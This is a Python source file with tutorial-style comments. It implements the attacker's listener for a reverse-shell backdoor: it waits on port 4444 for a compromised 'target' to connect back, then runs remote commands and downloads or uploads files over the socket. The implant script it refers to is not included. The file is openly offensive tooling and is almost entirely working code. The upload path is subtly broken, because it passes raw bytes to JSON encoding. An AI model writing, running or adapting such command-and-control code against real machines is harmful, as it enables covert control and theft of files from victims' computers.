#Imports the socket module to create and manage network connections.
import socket
# Imports the json module to encode and decode JSON data.
import json
# Imports the base64 module to encode and decode data in base64 format, used for file transfer.
import base64

# Defines a function to set up a server that listens for incoming connections.
def server(ip, port):
    # Declares the target variable as global so it can be accessed outside this function.
    global target
    # Creates a TCP socket.
    listener = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    # Sets the socket option to reuse the address. reuse this port even if the OS thinks it's still busy due to previous connections. 1 is enabled, 0 disabled
    listener.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    # Binds the socket to the specified IP address and port.
    listener.bind((ip, port))
    # Listens for incoming connections with a backlog of 0, meaning the server can accept one connection at a time.
    listener.listen(0)
    # Prints a message indicating the server is listening for connections.
    print("[+] Listening...")
    # Accepts an incoming connection and stores the connection object in target and the client's address in address.
    target, address = listener.accept()
    # Prints a message indicating a successful connection.
    print(f"[+] Got connection from {address}")

# Defines a function to send data to the connected target.
def send(data):
    # Converts the data to a JSON string.
    json_data = json.dumps(data)
    #  Sends the JSON-encoded data to the target.
    target.send(json_data.encode("utf-8"))

# Defines a function to receive data from the connected target.
def receive():
    # Initializes an empty string to store incoming data.
    json_data = ""
    # Starts an infinite loop to continuously receive data.
    while True:
        # Attempts to receive and decode the data.
        try:
            # Receives data from the target in chunks of 1024 bytes and decodes it.
            json_data += target.recv(1024).decode("utf-8")
            # Attempts to decode the JSON string into a Python object and return it.
            return json.loads(json_data)
        # Catches value errors (e.g., incomplete JSON data) and continues to receive more data.
        except ValueError:
            continue

# Defines a function to continuously receive and execute commands from the server.
def run():
    # Starts an infinite loop to keep receiving commands.
    while True:
        # Prompts the user to enter a command.
        command = input("Shell# :")
        # Sends the command to the target.
        send(command)
        # Checks if the command is 'exit'.
        if command == "exit":
            # Exits the loop, terminating the function.
            break
        # Checks if the command is 'cd' to change the directory.
        elif command[:2] == "cd" and len(command) > 1:
            # Continues to the next iteration without any additional action.
            continue
        # Checks if the command is 'download'.
        elif command[:8] == "download":
            # Opens the specified file in write-binary mode.
            with open(command[9:], "wb") as f:
                # Receives the file data from the target.
                file_data = receive()
                # Decodes the base64-encoded data and writes it to the file.
                f.write(base64.b64decode(file_data))
        elif command[:6] == "upload":
            # Opens the specified file in read-binary mode.
            with open(command[7:], "rb") as f:
                # Reads the file, encodes it in base64, and sends it to the target.
                send(base64.b64encode(f.read()))
        # Executes any other command.
        else:
            # Receives the result of the command execution from the target and encodes it to UTF-8.
            result = receive().encode("utf-8")
            # Decodes the result from UTF-8 and prints it.
            print(result.decode("utf-8"))

# local ip from cmd, port number can be anything
server("192.168.0.36", 4444)
run()

# to run this, just run both scripts, and in the server, you can begin manipulating directories